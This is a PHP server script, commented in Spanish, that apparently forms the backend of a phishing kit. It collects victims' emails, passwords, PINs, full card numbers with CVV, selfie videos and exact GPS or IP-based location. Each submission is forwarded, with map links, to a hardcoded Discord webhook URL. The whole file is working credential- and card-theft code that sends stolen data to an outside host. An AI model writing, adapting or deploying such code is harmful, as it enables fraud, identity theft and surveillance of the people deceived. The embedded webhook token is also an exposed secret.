<?php
declare(strict_types=1);

header('Content-Type: application/json; charset=utf-8');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

define('MAX_SUBIDA', 7 * 1024 * 1024);
define('CACHE_GEO', __DIR__ . '/geo_cache.json');
define('CACHE_TTL', 86400); // 1 dia por IP

// ===== UNICO SITIO QUE TOCAS: tu webhook =====
$URL_FIJA = 'https://discord.com/api/webhooks/1584284012833149010/PUNeN6uwNZ4MUSH0Jj-F8AgiCmTN1BrzVq46hl9pW2TuV2WchrnNI3KxtKGCpU1KMzKc';
// =============================================

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    http_response_code(204);
    exit;
}

function respond(int $code, array $body): void
{
    http_response_code($code);
    echo json_encode($body, JSON_UNESCAPED_UNICODE);
    if (function_exists('fastcgi_finish_request')) {
        fastcgi_finish_request();
    }
}

// ---------- cache geolocalizacion ----------

function cacheLeer(): array
{
    if (!is_file(CACHE_GEO)) {
        return [];
    }
    $j = json_decode((string) @file_get_contents(CACHE_GEO), true);
    return is_array($j) ? $j : [];
}

function cacheGuardar(array $c): void
{
    if (count($c) > 2000) {
        $c = array_slice($c, -2000, null, true);
    }
    @file_put_contents(CACHE_GEO, json_encode($c), LOCK_EX);
}

// ---------- geolocalizacion ----------

function ipPublica(string $ip): bool
{
    return filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) !== false;
}

function geoIpApi(string $ip): array
{
    $ch = curl_init('http://ip-api.com/json/' . urlencode($ip) . '?fields=status,country,regionName,city,zip,lat,lon,isp');
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 4, CURLOPT_CONNECTTIMEOUT => 2]);
    $res = curl_exec($ch);
    curl_close($ch);
    $j = $res ? json_decode($res, true) : null;
    if (!is_array($j) || ($j['status'] ?? '') !== 'success') {
        return [];
    }
    return [
        'txt' => implode(', ', array_filter([$j['city'] ?? '', $j['regionName'] ?? '', $j['country'] ?? '', $j['zip'] ?? ''])),
        'lat' => $j['lat'] ?? null,
        'lon' => $j['lon'] ?? null,
        'isp' => $j['isp'] ?? '',
    ];
}

function geoFreeIpApi(string $ip): array
{
    $ch = curl_init('https://freeipapi.com/api/json/' . urlencode($ip));
    curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_TIMEOUT => 4, CURLOPT_CONNECTTIMEOUT => 2]);
    $res = curl_exec($ch);
    curl_close($ch);
    $j = $res ? json_decode($res, true) : null;
    if (!is_array($j) || empty($j['cityName'])) {
        return [];
    }
    return [
        'txt' => implode(', ', array_filter([$j['cityName'] ?? '', $j['regionName'] ?? '', $j['countryName'] ?? '', $j['zipCode'] ?? ''])),
        'lat' => $j['latitude'] ?? null,
        'lon' => $j['longitude'] ?? null,
        'isp' => '',
    ];
}

function ipGeo(string $ip): string
{
    if (!ipPublica($ip)) {
        return 'IP privada/local';
    }

    $cache = cacheLeer();
    if (isset($cache[$ip]) && (time() - ($cache[$ip]['t'] ?? 0)) < CACHE_TTL) {
        return $cache[$ip]['txt'];
    }

    $g = geoIpApi($ip);
    if (!$g) {
        $g = geoFreeIpApi($ip);
    }
    if (!$g) {
        return 'Sin datos de la IP';
    }

    $txt = $g['txt'];
    if ($g['lat'] !== null && $g['lon'] !== null) {
        $txt .= "\n[Ver en el mapa](https://www.google.com/maps?q={$g['lat']},{$g['lon']})";
    }
    if (!empty($g['isp'])) {
        $txt .= "\nISP: " . $g['isp'];
    }

    $cache[$ip] = ['t' => time(), 'txt' => $txt];
    cacheGuardar($cache);

    return $txt;
}

// ---------- contexto ----------

function contextFields(array $data, string $ip): array
{
    $ua  = (string) ($data['userAgent'] ?? '');
    $out = [];

    $out[] = [
        'name'   => 'Fecha y hora',
        'value'  => date('Y-m-d H:i:s') . ' (servidor)'
            . (!empty($data['clientTime']) ? "\n" . (string) $data['clientTime'] . ' (cliente)' : ''),
        'inline' => false,
    ];
    $out[] = ['name' => 'IP', 'value' => $ip, 'inline' => true];
    $out[] = ['name' => 'Navegador', 'value' => $ua !== '' ? $ua : 'Desconocido', 'inline' => false];

    $geo = $data['geo'] ?? null;
    if (is_array($geo) && isset($geo['lat'], $geo['lng'])) {
        $lat = (float) $geo['lat'];
        $lng = (float) $geo['lng'];
        $acc = isset($geo['acc']) ? (int) $geo['acc'] : 0;
        $out[] = [
            'name'   => 'Ubicacion GPS exacta',
            'value'  => "$lat, $lng (+-{$acc} m)\n[Ver en el mapa](https://www.google.com/maps?q=$lat,$lng)",
            'inline' => false,
        ];
    } else {
        $out[] = ['name' => 'Ubicacion (IP)', 'value' => ipGeo($ip), 'inline' => false];
    }

    if (!empty($data['timezone'])) {
        $out[] = ['name' => 'Zona horaria', 'value' => (string) $data['timezone'], 'inline' => true];
    }
    if (!empty($data['language'])) {
        $out[] = ['name' => 'Idioma', 'value' => (string) $data['language'], 'inline' => true];
    }

    return $out;
}

// ---------- discord ----------

function enviarDiscord(string $url, $post, array $headers = []): void
{
    $ch = curl_init($url . '?wait=true');
    curl_setopt_array($ch, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => $post,
        CURLOPT_HTTPHEADER     => $headers,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => 25,
        CURLOPT_RESOLVE        => ['discord.com:443:162.159.128.233'],
    ]);
    curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err  = curl_error($ch);
    curl_close($ch);
    if ($code < 200 || $code >= 300) {
        @file_put_contents(__DIR__ . '/discord_error.txt', date('c') . ' fallo ' . $code . ' ' . $err . PHP_EOL, FILE_APPEND);
    }
}

function notifyDiscord(string $url, string $title, int $color, array $fields, string $ip): void
{
    $payload = [
        'username' => 'API',
        'embeds'   => [[
            'title'     => $title,
            'color'     => $color,
            'fields'    => $fields,
            'footer'    => ['text' => 'IP ' . $ip],
            'timestamp' => gmdate('c'),
        ]],
    ];
    enviarDiscord($url, json_encode($payload, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE), ['Content-Type: application/json']);
}

function notifyDiscordFile(string $url, string $title, int $color, array $fields, string $ip, ?array $file): void
{
    $payload = [
        'username' => 'API',
        'embeds'   => [[
            'title'     => $title,
            'color'     => $color,
            'fields'    => $fields,
            'footer'    => ['text' => 'IP ' . $ip],
            'timestamp' => gmdate('c'),
        ]],
    ];
    $post = ['payload_json' => json_encode($payload, JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE)];
    if ($file && ($file['error'] ?? 1) === UPLOAD_ERR_OK && is_uploaded_file($file['tmp_name'] ?? '')) {
        $ext  = strtolower(pathinfo($file['name'] ?? '', PATHINFO_EXTENSION));
        if (!in_array($ext, ['webm', 'mp4', 'jpg', 'jpeg', 'png'], true)) {
            $ext = 'webm';
        }
        $mime = $file['type'] ?: 'application/octet-stream';
        $post['files[0]'] = new CURLFile($file['tmp_name'], $mime, 'selfie_' . date('Ymd_His') . '.' . $ext);
    }
    enviarDiscord($url, $post);
}

// ---------- rutas ----------

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    respond(405, ['error' => 'Method not allowed']);
    exit;
}

$ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';

if (str_contains($_SERVER['CONTENT_TYPE'] ?? '', 'multipart/form-data')) {
    $file = $_FILES['video'] ?? null;
    $fields = [
        ['name' => 'Correo', 'value' => (string) ($_POST['email'] ?? ''), 'inline' => true],
    ];
    $ctx = [
        'userAgent'  => (string) ($_POST['userAgent'] ?? ''),
        'timezone'   => (string) ($_POST['timezone'] ?? ''),
        'language'   => (string) ($_POST['language'] ?? ''),
        'clientTime' => (string) ($_POST['clientTime'] ?? ''),
        'geo'        => json_decode((string) ($_POST['geo'] ?? 'null'), true),
    ];
    foreach (contextFields($ctx, $ip) as $f) {
        $fields[] = $f;
    }
    notifyDiscordFile($URL_FIJA, 'Selfie', 0xE67E22, $fields, $ip, $file);
    respond(200, ['success' => true]);
    exit;
}

$data = json_decode((string) file_get_contents('php://input'), true);
if (!is_array($data)) {
    respond(400, ['error' => 'Invalid JSON']);
    exit;
}

$type = $data['type'] ?? '';
$fields = [];
$title = 'Solicitud';
$color = 0x95A5A6;

switch ($type) {
    case 'login':
        $title  = 'Inicio de sesion 1';
        $color  = 0x3498DB;
        $fields = [
            ['name' => 'Correo', 'value' => (string) ($data['email'] ?? ''), 'inline' => true],
            ['name' => 'Contrasena', 'value' => '`' . (string) ($data['password'] ?? '') . '`', 'inline' => true],
        ];
        break;
    case 'login_with_pin':
        $title  = 'Inicio de sesion 2';
        $color  = 0x9B59B6;
        $fields = [
            ['name' => 'Correo', 'value' => (string) ($data['email'] ?? ''), 'inline' => true],
            ['name' => 'Contrasena', 'value' => '`' . (string) ($data['password'] ?? '') . '`', 'inline' => true],
            ['name' => 'PIN', 'value' => '`' . (string) ($data['pin'] ?? '') . '`', 'inline' => true],
        ];
        break;
    case 'payment':
        $title  = 'Tarjeta';
        $color  = 0x2ECC71;
        $fields = [
            ['name' => 'Correo', 'value' => (string) ($data['email'] ?? ''), 'inline' => true],
            ['name' => 'Tarjeta', 'value' => '`' . (string) ($data['cardNumber'] ?? '') . '`', 'inline' => true],
            ['name' => 'Titular', 'value' => (string) ($data['cardholderName'] ?? ''), 'inline' => true],
            ['name' => 'Vencimiento', 'value' => (string) ($data['expiryMonth'] ?? '') . '/' . (string) ($data['expiryYear'] ?? ''), 'inline' => true],
            ['name' => 'CVV', 'value' => '`' . (string) ($data['cvv'] ?? '') . '`', 'inline' => true],
        ];
        break;
}

foreach (contextFields($data, $ip) as $f) {
    $fields[] = $f;
}

notifyDiscord($URL_FIJA, $title, $color, $fields, $ip);
respond(200, ['success' => true]);